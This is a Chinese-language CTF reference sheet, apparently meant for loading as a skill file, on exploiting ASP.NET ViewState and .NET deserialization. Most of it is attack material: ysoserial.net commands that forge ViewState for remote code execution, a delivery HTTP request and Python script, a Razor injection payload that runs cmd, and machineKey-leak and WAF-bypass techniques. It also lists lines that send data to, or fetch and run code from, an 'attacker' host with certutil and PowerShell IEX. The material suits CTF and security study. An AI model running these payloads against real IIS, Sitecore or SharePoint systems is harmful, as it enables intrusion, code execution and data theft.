---
title: CTF Web - ASP.NET / .NET 反序列化与 ViewState
categories: ["web"]
topics:
  - ViewState
  - machineKey
  - ysoserial.net
  - BinaryFormatter
  - ObjectDataProvider
  - TypeConfuseDelegate
  - LosFormatter
  - ASP.NET Core
  - Razor SSTI
  - IIS
signals:
  - .aspx
  - __VIEWSTATE
  - machineKey
  - ysoserial.net
  - ASP.NET
  - IIS
  - .NET
  - Razor
  - __VIEWSTATEGENERATOR
  - ViewStateUserKey
  - LosFormatter
  - BinaryFormatter
  - web.config
  - trace.axd
  - X-Powered-By
load_when: 题目出现 .aspx 页面、__VIEWSTATE 隐藏域或 ASP.NET_SessionId，怀疑 machineKey 泄露需要伪造 ViewState，或要打 .NET BinaryFormatter/Razor 链时。
---

# CTF Web - ASP.NET / .NET 反序列化与 ViewState

> **适用版本**: .NET Framework 2.0–4.8.1, ASP.NET Core 2.1–9.0, IIS 7.5–10.0, ysoserial.net 1.36+
> **最后更新**: 2026-11-29
> **覆盖**: IIS 指纹、ViewState 结构、machineKey 算法、已知/未知 key 两条路、.NET gadget、Core 差异、Razor、短文件名
> **参考**: HackTricks ViewState, Soroush Dalili, Microsoft Security Blog, ysoserial.net, Badsecrets

---

## Table of Contents
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
  - [ViewState 二进制结构](#viewstate-二进制结构)
  - [machineKey 与保护算法](#machinekey-与保护算法)
  - [已知 machineKey：伪造 ViewState](#已知-machinekey伪造-viewstate)
  - [未知 key：泄露路径](#未知-key泄露路径)
  - [ViewStateUserKey 与 4.5 强制 MAC](#viewstateuserkey-与-45-强制-mac)
  - [其他 Gadget 与 Formatter](#其他-gadget-与-formatter)
  - [ASP.NET Core 与 Razor](#aspnet-core-与-razor)
  - [IIS 短文件名与权限](#iis-短文件名与权限)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

---

## 识别与 Triage

第一步永远是确认「是不是 WebForms」。MVC/Core 没有 `__VIEWSTATE`，反序列化面完全不同，认错框架会浪费一整轮。

1. 响应头：`X-Powered-By: ASP.NET`、`X-AspNet-Version: 4.0.30319`、`Server: Microsoft-IIS/10.0`、`X-AspNetMvc-Version`。
2. Cookie：`ASP.NET_SessionId=`（WebForms/MVC）、`.ASPXAUTH`（Forms 认证）、`.AspNetCore.Cookies`（Core）。
3. 扩展名/路由：`.aspx`、`.ashx`、`.asmx`、`.svc`、`.axd`、`/Home/Index`。
4. 任意表单页搜 `__VIEWSTATE`、`__VIEWSTATEGENERATOR`、`__EVENTVALIDATION`。
5. 错误页：`Server Error in '/' Application.`，堆栈含 `C:\Windows\Microsoft.NET\Framework64\v4.0.30319\`；试 `/trace.axd`。

| 现象 | 推断 | 下一步 |
|------|------|--------|
| `__VIEWSTATE` 有值，提交后 500 MAC failed | WebForms + MAC 开启 | 找 key，按 4.5 规则伪造 |
| `__VIEWSTATEGENERATOR` 存在 | 老版本常用它推导 | 走 `--generator` 路线 |
| `/trace.axd` 200 | 追踪开启 | 读物理路径与请求头 |
| `Server: Microsoft-IIS/8.5` 且 404/403 有差异 | 短文件名可能可用 | `~1` 枚举 |

`X-AspNet-Version: 4.0.30319` 是 CLR 版本，不是 Framework 版本；4.5+ 下 `enableViewStateMac="false"` 会直接抛异常。

---

## 核心知识点

### ViewState 二进制结构

Base64 解码后是「MAC + 魔数 + 长度 + 序列化流 + 填充」：

| 段 | 长度 | 说明 |
|----|------|------|
| MAC | 20/32/48/64 字节 | HMACSHA1 为 20，覆盖其后全部字节 |
| 魔数 | 2 字节 | `FF 01`，ObjectStateFormatter 流标记 |
| 长度 | 4 字节 | 小端，后续数据长度 |
| 数据 | 变长 | `FF 01` 后可能是 zlib(`78 9C`)/gzip(`1F 8B`) 压缩，或 AES 密文 |
| 填充 | 0–3 字节 | 4 字节对齐 |

偏移随版本/加密/压缩而变，别硬编码。解码：Base64 → 逐字节试 `raw[20:22]`、`raw[32:34]` 是否等于 `FF 01`；命中则 `body = raw[maclen+6:]`，按 `78 9C` 走 `zlib.decompress`、`1F 8B` 走 `gzip.decompress`。解出后用 `strings` 看控件树与业务类型名（`System.Web.UI.WebControls`、`DataSet`、自定义 `Serializable` 类）——这些类型名直接决定哪条 gadget 可用。

`LosFormatter` 与 `ObjectStateFormatter` 都产出 `FF 01` 头，都走 BinaryFormatter 式类型解析。**能控制 ViewState 明文 = 能控制反序列化类型**。

### machineKey 与保护算法

```xml
<system.web>
  <machineKey validationKey="3D4E...（40/64/128 hex）"
              decryptionKey="A1B2...（32/48/64 hex）"
              validation="HMACSHA256" decryption="AES" />
</system.web>
```

| 属性 | 取值 | 约束 |
|------|------|------|
| `validation` | SHA1, MD5, HMACSHA256/384/512, 3DES, AES | 少见 `AES`/`3DES` 是「加密+MAC」模式 |
| `decryption` | Auto, DES, 3DES, AES | AES 默认 256 位 |
| `validationKey` | 40 hex=SHA1，64=SHA256，128=SHA512 | 长度与算法不匹配会抛 `CryptographicException` |
| `decryptionKey` | 32 hex=128 位，48=192，64=256 | `AutoGenerate,IsolateApps` 时按应用派生 |

两条硬规则：

1. **.NET < 4.5**：只要 `validationKey` + 算法就能伪造。即便 `ViewStateEncryptionMode="Always"`，从请求里删掉 `__VIEWSTATEENCRYPTED` 字段，服务端仍接受「只签名不加密」的 payload。
2. **.NET >= 4.5**（`compatibilityMode="Framework45"`）：必须同时有 `validationKey` 与 `decryptionKey`，且派生绑定**页面路径**与**应用路径**，缺一即 500。

4.5.2 起微软强制 MAC，`enableViewStateMac="false"` 被忽略/抛错，所以只能拿 key，不能关校验。

### 已知 machineKey：伪造 ViewState

```bash
# 老目标（.NET <= 4.0）：有 __VIEWSTATEGENERATOR 就够
ysoserial.exe -p ViewState -g TypeConfuseDelegate -c "cmd /c whoami" \
  --generator=CA0B0334 --islegacy --validationalg="SHA1" --validationkey="<K>"

# 新目标（.NET >= 4.5）：path + apppath + 双 key
ysoserial.exe -p ViewState -g TextFormattingRunProperties -c "cmd /c whoami" \
  --path="/content/default.aspx" --apppath="/" \
  --validationalg="HMACSHA256" --validationkey="<K>" \
  --decryptionalg="AES" --decryptionkey="<D>"
```

产物替换字段即可，其余字段原样保留：

```http
POST /content/default.aspx HTTP/1.1
Host: target:8080
Content-Type: application/x-www-form-urlencoded

__VIEWSTATE=<payload，URL 编码>__VIEWSTATEGENERATOR=CA0B0334&__EVENTVALIDATION=<原值>&btnSubmit=Submit
```

- 有 `ViewStateUserKey` 补 `--viewstateuserkey="<值>"`；失败先 `--isdebug` 打印派生值，核对 `--path` 与地址栏完全一致（含虚拟目录、大小写）。
- gadget 优先级：`TypeConfuseDelegate`（短、稳）→ `TextFormattingRunProperties`（4.5+ 友好）→ `ActivitySurrogateDisableTypeCheck`（绕 4.8 类型检查）。

### 未知 key：泄露路径

| 路径 | 做法 | 成功率 |
|------|------|--------|
| 配置备份 | `/web.config.bak`、`.old`、`~`、`.zip`、`/bin/`、`/App_Data/` | 高（CTF 常见） |
| 目录遍历/LFI | `?file=../web.config`、`download.aspx?f=` | 高 |
| `/trace.axd` | 逐条看 `Physical Path`、`APPL_MD_PATH`、请求头 | 中 |
| 公开/示例 key | 厂商样例配置、教程硬编码、Sitecore 旧样例 | 中 |

IIS 默认对 `*.config` 返回 404，但**备份后缀**常被静态处理器放行，这是最经典的一步。`trace.axd` 的价值是同时给出真实页面路径（修正 `--path`）与虚拟目录（修正 `--apppath`）。

2025 年真实案例：攻击者用公开披露的 ASP.NET machine key 批量伪造 ViewState；Sitecore 因复用文档里的示例 `machineKey`，被 `/-/sitecore/blocked.aspx` 未授权打穿。CTF 里同样常见「key 写在 Dockerfile/README」。

### ViewStateUserKey 与 4.5 强制 MAC

典型写法是在 `OnInit` 里 `ViewStateUserKey = Session.SessionID;`（或 `User.Identity.Name`）。它把 ViewState 绑定到会话，换会话旧 payload 立即失效，报错仍是：

```
Validation of viewstate MAC failed. If this application is hosted by a Web Farm or cluster,
ensure that <machineKey> configuration specifies the same validationKey and validation algorithm.
```

恢复顺序：Cookie 里的 `ASP.NET_SessionId` → `__AntiXsrfToken` / `__RequestVerificationToken` → 页面 JS 里的赋值 → 登录一个账号用其 `User.Identity.Name`。`Badsecrets` 会自动试常见候选（SessionID、AntiXsrf、小字典），比手搓快。

### 其他 Gadget 与 Formatter

| Formatter / 入口 | 场景 | ysoserial.net |
|------------------|------|---------------|
| `BinaryFormatter` | `Session["x"]`、老 ViewState | `-f BinaryFormatter`（默认） |
| `LosFormatter` | `__VIEWSTATE`、`__EVENTVALIDATION` | `-f LosFormatter` |
| `ObjectStateFormatter` | 2.0+ 默认视图状态 | `-f ObjectStateFormatter` |
| `SoapFormatter` | 老 Remoting、SOAP 接口 | `-f SoapFormatter` |
| `NetDataContractSerializer` | WCF `net.tcp`/`binary` | `-f NetDataContractSerializer` |
| `XamlReader.Parse` | WPF/XAML 解析点 | `-g XamlAssemblyLoadFromFile` |

gadget：`ObjectDataProvider` + `ExpandedWrapper<T>`（PresentationFramework，最经典）；`TypeConfuseDelegate`（mscorlib，`Comparison<string>` 委托链）；`TextFormattingRunProperties`（4.5+）；`ActivitySurrogateDisableTypeCheck`（先关类型检查再跑别的链）；`WindowsIdentity`（需 token）；`SessionSecurityTokenHandler`（SharePoint `FedAuth`）。.NET 4.8 加了白名单，顺序：`TypeConfuseDelegate` → `TextFormattingRunProperties` → `ActivitySurrogateDisableTypeCheck` 组合。

### ASP.NET Core 与 Razor

Core 没有 ViewState/machineKey，等价物是 Data Protection key ring：

| 项目 | Framework | Core |
|------|-----------|------|
| Cookie 保护 | machineKey | `Microsoft.AspNetCore.DataProtection`，purpose string 如 `...CookieAuthenticationMiddleware` |
| 密钥存储 | `web.config`/注册表 | `%LOCALAPPDATA%\ASP.NET\DataProtection-Keys`、`/var/aspnetcore/DataProtection-Keys`、容器 `/keys` |
| 伪造条件 | 双 key | key ring XML + 相同 purpose + 相同 application discriminator |
| 泄露点 | `web.config.bak` | 目录遍历读 `*.xml`、`appsettings.json`、环境变量 |

- `ASPNETCORE_ENVIRONMENT=Development` 打开 Developer Exception Page，堆栈带源码路径、SQL、配置值。
- `appsettings.Development.json`、`launchSettings.json` 常被误打包。
- Core 默认 `System.Text.Json` 不解析 `$type`，但 `Newtonsoft.Json` + `TypeNameHandling.All` 仍是 RCE；`BinaryFormatter` 在 .NET 5+ 抛 `PlatformNotSupportedException`。
- 认证 Cookie 值以 `CfDJ8` 开头即 Data Protection 格式。

Razor 两种形态：模板注入（RazorLight/RazorEngine 把用户输入当模板，先 `@(7*7)` 回显 49，再 `@{ System.Diagnostics.Process.Start("cmd","/c whoami"); }`）；或拿到写权限后直接写 `.cshtml`，等价于写 aspx。payload 要短，长 payload 的编译错误会掩盖注入是否成立。

### IIS 短文件名与权限

8.3 短名只在文件由支持 8.3 的 API 创建时存在，判据是 **404 与 400/403 的差异**：

| 响应 | 含义 |
|------|------|
| 404 | 短名不存在 |
| 400/500 | 存在但请求非法（多为目录） |
| 403 | 存在但无权限 |

常探：`/web~1.con`、`/global~1.asax`、`/bin~1`、`/app_da~1`。其他面：`PUT` 返回 201 即 WebDAV 可写（改名 `.aspx`）；`/aspnet_client/` 常可写；`/bin/`、`/App_Code/` 403 但可推断结构；`*.asax`、`*.config` 若 MIME 映射错误会源码泄露；`_vti_bin/` 老站常见。

---

## 攻击链与解题流程

**Step 1 确认框架**：`curl -i` 看头，`curl -s /Default.aspx | grep -o '__VIEWSTATE[^>]*'`。有 ViewState 才走本线。

**Step 2 解码样本**：保存 `__VIEWSTATE`、`__VIEWSTATEGENERATOR`、`__EVENTVALIDATION`、Cookie、完整路径。解出可读类型名 = 未加密只差 key；解出随机字节 = 加密，需要 decryptionKey。

**Step 3 拿 key**：备份文件 → LFI → `trace.axd` → 公开 key 字典。确认算法、两个 key 的 hex 长度、是否 `IsolateApps`。

**Step 4 校准路径**：`--path` 用真实 `.aspx` 路径，`--apppath` 用虚拟目录（根为 `/`），错了两者报错完全一样。

**Step 5 投递**：

```bash
ysoserial.exe -p ViewState -g TypeConfuseDelegate -c "cmd /c type C:\flag.txt" \
  --path="/Default.aspx" --apppath="/" \
  --validationalg="SHA1" --validationkey="<K>" --islegacy
```

**Step 6 取回显**：ViewState 是盲执行，三条路——写 Web 目录再 GET；`certutil -urlcache -f http://attacker/?d=<data>`；`powershell -c "IEX(New-Object Net.WebClient).DownloadString('http://attacker/a.ps1')"`。

| 现象 | 原因 | 处理 |
|------|------|------|
| 500 MAC failed | key/算法/path 任一错 | `--isdebug` 逐项核对 |
| 500 无 MAC 字样 | 反序列化阶段异常 | 换 gadget/formatter |
| 302 回登录页 | 页面要认证 | 注册登录后带 Cookie 打 |
| 400 请求过长 | 长度限制 | `--minify` 或改 GET |
| 200 无效果 | 控件未处理 | `__EVENTTARGET` 指向真实按钮 |

---

## 常见变体与绕过

- **加密 + 无 decryptionKey**：老版本删 `__VIEWSTATEENCRYPTED` 降级为只签名；4.5+ 无效，继续找 key。`decryption="Auto"` 按 AES-256 试。
- **ViewStateUserKey 绑会话**：很多站接受客户端指定的 `ASP.NET_SessionId`，固定它再生成 payload，一次成功。
- **IsolateApps**：key 由应用路径派生，`--apppath` 必须用 `trace.axd` 里的 `APPL_MD_PATH` 真值。
- **WAF 拦 Base64**：`--minify`；拆到 `__VIEWSTATE` + `__EVENTVALIDATION`；改 GET；Content-Type 换 `multipart/form-data`。
- **SharePoint/Sitecore**：`/_layouts/15/ToolPane.aspx`、`/-/sitecore/blocked.aspx` 都在认证前处理 ViewState，CTF 常以「仿企业站」出现。
- **ASP.NET 1.1**：无 MAC 无加密，Base64 解码就是 LosFormatter 流，改完重编码即可。

---

## 工具与脚本模板

**ysoserial.net**：`--help` 列 gadget；`--minify` 压体积；`--isdebug` 打印派生值；`--isencrypted` 让老目标看起来仍是密文。

**投递脚本**（抓字段 → 替换 → POST）：

```python
import re, requests
s = requests.Session()
html = s.get("http://target/Default.aspx").text
grab = lambda n: (re.search(r'name="%s"[^>]*value="([^"]*)"' % n, html) or [None,""])[1]
data = {"__VIEWSTATE": open("vs.b64").read().strip(),
        "__VIEWSTATEGENERATOR": grab("__VIEWSTATEGENERATOR"),
        "__EVENTVALIDATION": grab("__EVENTVALIDATION"), "btnSubmit": "Submit"}
print(s.post("http://target/Default.aspx", data=data, allow_redirects=False).status_code)
```

**短名探测**：

```bash
for p in web~1.con global~1.asax bin~1 app_da~1; do
  echo "$p -> $(curl -s -o /dev/null -w '%{http_code}' http://target/$p)"; done
```

其他：`badsecrets` 判弱/公开密钥（machineKey、JWT、Flask、Django），`ViewStateDecoder` 直接看结构，`dotnet-dump`/`dotnet-script` 本机复现 gadget，Linux 下跑 ysoserial.net 需 `mono`。

---

## 易错点与验证

1. key 长度与算法不匹配 → `CryptographicException`，不是 MAC failed，先数 hex 长度。
2. `--path` 少虚拟目录 → MAC 全错，与 key 错无法区分。
3. `+` 未编码 → 表单解码成空格，Base64 失败，返回 400 或空 ViewState。
4. 没带 `__EVENTVALIDATION` → `Invalid postback or callback argument`，容易误判成 ViewState 问题。
5. gadget 与 .NET 版本不匹配 → 4.8 上换 `TextFormattingRunProperties` 或加 `ActivitySurrogateDisableTypeCheck`。
6. 命令无回显就以为失败 → 先写文件或 DNS 外带。
7. `__VIEWSTATE` 为空串 → 页面 `EnableViewState="false"`，此路不通。
8. Docker 里 `AutoGenerate` 未持久化 → 重启换 key，必须同一容器生命周期内完成。

验证顺序：稳定复现 500 MAC failed（校验链路对）→ 正确 key 后 200/302（payload 被接受）→ 写文件/外带确认执行。

---

## 进阶方向

- **横向**：农场内 key 复用，一台打穿即可伪造 `.ASPXAUTH` 登录其他节点。
- **状态字段组合**：`__EVENTVALIDATION`、`__EVENTTARGET`、`__VIEWSTATEENCRYPTED` 参与同一套状态机，可绕页面级校验。
- **Data Protection**：拿到 key ring 后复刻 purpose string 即可伪造任意 Core Cookie，原理同 machineKey。
- **WCF/Remoting**：`NetDataContractSerializer`、`SoapFormatter` 的 gadget 面比 BinaryFormatter 宽，遇 `.svc` 先试。
- **.NET 内存马**：`HttpModule`/`HttpHandler` 动态注册（`PreApplicationStartMethod`），IIS 重启才失效。
---

## 参考来源

- [HackTricks — Exploiting __VIEWSTATE knowing the secrets](https://hacktricks.wiki/en/pentesting-web/deserialization/exploiting-__viewstate-knowing-the-secret.html) — 访问于 2026-11-29
- [Soroush Dalili — Exploiting Deserialisation in ASP.NET via ViewState](https://soroush.me/blog/exploiting-deserialisation-in-asp-net-via-viewstate) — 访问于 2026-11-29
- [Microsoft Security Blog — Code injection using publicly disclosed ASP.NET machine keys](https://www.microsoft.com/en-us/security/blog/2025/02/06/code-injection-attacks-using-publicly-disclosed-asp-net-machine-keys/) — 访问于 2026-11-29
- [pwntester/ysoserial.net](https://github.com/pwntester/ysoserial.net) — 访问于 2026-11-29
- [blacklanternsecurity/badsecrets](https://github.com/blacklanternsecurity/badsecrets) — 访问于 2026-11-29
- [Google Cloud — ViewState Deserialization Zero-Day in Sitecore](https://cloud.google.com/blog/topics/threat-intelligence/viewstate-deserialization-zero-day-vulnerability) — 访问于 2026-11-29
- [SANS ISC — Stealing Machine Keys for fun and profit](https://isc.sans.edu/diary/32174) — 访问于 2026-11-29
- [microsoft/dotnet — No longer able to set EnableViewStateMac to false](https://github.com/microsoft/dotnet/blob/main/Documentation/compatibility/no-longer-able-to-set-enableviewstatemac-to-false.md) — 访问于 2026-11-29
